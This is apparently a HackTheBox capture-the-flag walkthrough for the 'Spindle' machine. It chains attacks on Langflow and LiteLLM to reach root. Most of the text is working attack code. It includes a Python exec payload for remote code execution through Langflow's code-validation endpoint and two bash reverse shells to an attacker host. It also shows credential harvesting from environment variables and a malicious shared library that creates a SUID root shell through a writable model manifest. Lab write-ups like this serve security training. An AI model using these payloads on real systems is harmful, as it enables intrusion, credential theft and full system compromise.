# HackTheBox — Spindle

**Difficulty:** Easy  
**OS:** Linux  
**Target:** <REDACTED_IP>

> IP address, tokens, API keys and flags are intentionally redacted.

## Enumeration

~~~bash
nmap -sV -p- --min-rate 2000 <REDACTED_IP>
~~~

Open ports:

~~~text
22/tcp  open  ssh
80/tcp  open  http
~~~

HTTP redirected to a virtual host:

~~~bash
curl -i http://<REDACTED_IP>/
~~~

The response contained:

~~~http
Location: http://spindle.htb/
~~~

I added the hostname:

~~~bash
echo '<REDACTED_IP> spindle.htb' | sudo tee -a /etc/hosts
nmap -sV -p 22,80 spindle.htb
export BASE=http://spindle.htb
~~~

## Langflow Auto-Login

~~~bash
export TOKEN=$(curl -s "$BASE/api/v1/auto_login" | jq -r '.access_token')
echo "$TOKEN"
~~~

The endpoint returned a JWT without credentials.

## Langflow RCE

The /api/v1/validate/code endpoint executes top-level Python function definitions during validation. Python default arguments are evaluated when a function is defined, allowing command execution.

~~~bash
rce() {
    CMD_B64=$(printf '%s' "$1" | base64 -w0)

    CODE="def exploit(cd=exec('raise Exception(__import__(\"subprocess\").check_output(\"echo $CMD_B64 | base64 -d | sh\", shell=True))')): pass"

    curl -s -X POST "$BASE/api/v1/validate/code" \
        -H "Authorization: Bearer $TOKEN" \
        -H "Content-Type: application/json" \
        --data "$(jq -nc --arg code "$CODE" '{code:$code}')" |
        jq -r '.function.errors[]?'
}
~~~

RCE confirmation:

~~~bash
rce 'id; hostname; pwd'
~~~

This executed inside the Langflow container as the user account.

## Container Reverse Shell

On the attack machine:

~~~bash
rlwrap nc -lvnp 4444
~~~

Then:

~~~bash
rce "bash -c 'bash -i >& /dev/tcp/<REDACTED_VPN_IP>/4444 0>&1'"
~~~

Shell stabilisation:

~~~bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
stty rows 40 columns 120
~~~

## Credential Discovery

~~~bash
env | grep -E 'OPENAI|LANGFLOW'
~~~

Important values:

~~~text
OPENAI_API_BASE=http://172.17.0.1:4000/v1
OPENAI_API_KEY=<REDACTED_API_KEY>
~~~

The internal LiteLLM service was reachable:

~~~bash
curl -s http://172.17.0.1:4000/health/liveliness

curl -s http://172.17.0.1:4000/v1/models \
  -H "Authorization: Bearer $OPENAI_API_KEY"
~~~

## LiteLLM MCP Command Execution

I started another listener:

~~~bash
nc -lvnp 4445
~~~

The LiteLLM MCP test endpoint accepted a stdio configuration and executed the supplied command on the host:

~~~bash
curl -s -X POST http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer $OPENAI_API_KEY" \
  -H "Content-Type: application/json" \
  -d '{
    "server_name":"test",
    "transport":"stdio",
    "command":"/bin/bash",
    "args":["-c","bash -i >& /dev/tcp/<REDACTED_VPN_IP>/4445 0>&1"],
    "env":{},
    "mcp_access_groups":[],
    "available_on_public_internet":false,
    "allow_all_keys":false
  }'
~~~

The HTTP response could report an MCP connection error, but the command still executed and the reverse shell arrived at the listener.

Host enumeration:

~~~bash
id
hostname
find /home /root -type f -name 'user.txt' 2>/dev/null
~~~

The user flag was located at /home/litellm/user.txt:

~~~bash
cat /home/litellm/user.txt
~~~

Output:

~~~text
<REDACTED_USER_FLAG>
~~~

## Privilege Escalation Enumeration

The model directory was writable:

~~~bash
ls -ld /var/lib/spindle/models/current
namei -l /var/lib/spindle/models/current
~~~

The manifest contained an empty custom operations list:

~~~bash
cat /var/lib/spindle/models/current/manifest.json
~~~

~~~json
"custom_ops": []
~~~

A systemd path unit watched the manifest:

~~~bash
systemctl list-units --type=path --all | grep -i spindle

cat /etc/systemd/system/spindle-model-loader.path
cat /etc/systemd/system/spindle-model-loader.service
cat /etc/systemd/system/spindle-model-server.service
~~~

The model server ran as root and loaded libraries from the custom_ops list using register_custom_ops_library().

## Malicious Shared Library

I created a shared library with a constructor that copied Bash and enabled the SUID bit:

~~~bash
cat > /tmp/payload.c <<'EOF'
#include <stdlib.h>

__attribute__((constructor))
static void init(void) {
    system("cp /bin/bash /var/lib/spindle/models/current/rootbash");
    system("chmod 4755 /var/lib/spindle/models/current/rootbash");
}
EOF
~~~

Compile:

~~~bash
gcc -shared -fPIC \
  -o /var/lib/spindle/models/current/custom_ops.so \
  /tmp/payload.c
~~~

Modify the manifest:

~~~bash
python3 - <<'PY'
import json

path = "/var/lib/spindle/models/current/manifest.json"

with open(path) as f:
    manifest = json.load(f)

manifest["custom_ops"] = ["custom_ops.so"]

with open(path, "w") as f:
    json.dump(manifest, f, indent=2)
    f.write("\n")
PY
~~~

Trigger the watcher:

~~~bash
touch /var/lib/spindle/models/current/manifest.json
sleep 5
ls -l /var/lib/spindle/models/current/rootbash
~~~

The resulting binary was owned by root and had the SUID bit set.

## Root Shell

~~~bash
/var/lib/spindle/models/current/rootbash -p
~~~

Verification:

~~~bash
id
whoami
cat /root/root.txt
~~~

~~~text
<REDACTED_ROOT_FLAG>
~~~

## Attack Chain Summary

~~~text
Langflow auto_login
  -> /api/v1/validate/code RCE
  -> Container shell as user
  -> Leaked LiteLLM API key
  -> LiteLLM MCP stdio command execution
  -> Host shell as litellm
  -> Writable ONNX manifest
  -> systemd model reload watcher
  -> Root model server loads malicious .so
  -> SUID bash
  -> Root
~~~

## Flags

~~~text
User flag: <REDACTED_USER_FLAG>
Root flag: <REDACTED_ROOT_FLAG>
~~~
